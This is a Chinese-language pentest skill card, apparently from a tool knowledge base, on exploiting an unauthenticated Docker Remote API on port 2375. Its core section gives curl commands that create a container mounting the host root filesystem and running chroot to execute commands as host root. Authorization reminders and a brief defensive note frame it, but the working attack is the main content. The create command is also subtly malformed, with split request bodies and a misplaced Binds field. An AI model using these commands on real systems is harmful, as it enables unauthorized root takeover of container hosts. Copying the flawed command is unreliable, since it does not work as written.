---
title: "Docker：Docker API 远程暴露（利用）"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "docker,api,远程暴露,利用,next-gen,cloud,docker-api-exposed-attack,md,｜云安全·攻击利用阶段｜2375,未授权=远程,root,2376,tls,弱配置同罪,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/docker-api-exposed-attack.md"
---

# Docker：Docker API 远程暴露（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：2375 未授权=远程 root，2376 TLS 弱配置同罪 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
curl -s -XPOST http://TARGET:2375/containers/create?name=p -H 'Content-Type: application/json' -d '{"Image":"alpine","Cmd":["chroot","/host","id"]}' -d '{"Binds":["/:/host"]}'
curl -s -XPOST http://TARGET:2375/containers/p/start
curl -s http://TARGET:2375/containers/p/logs?stdout=1
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：docker
- 用 skill_search 检索：api-exposed
- 用 skill_search 检索：利用
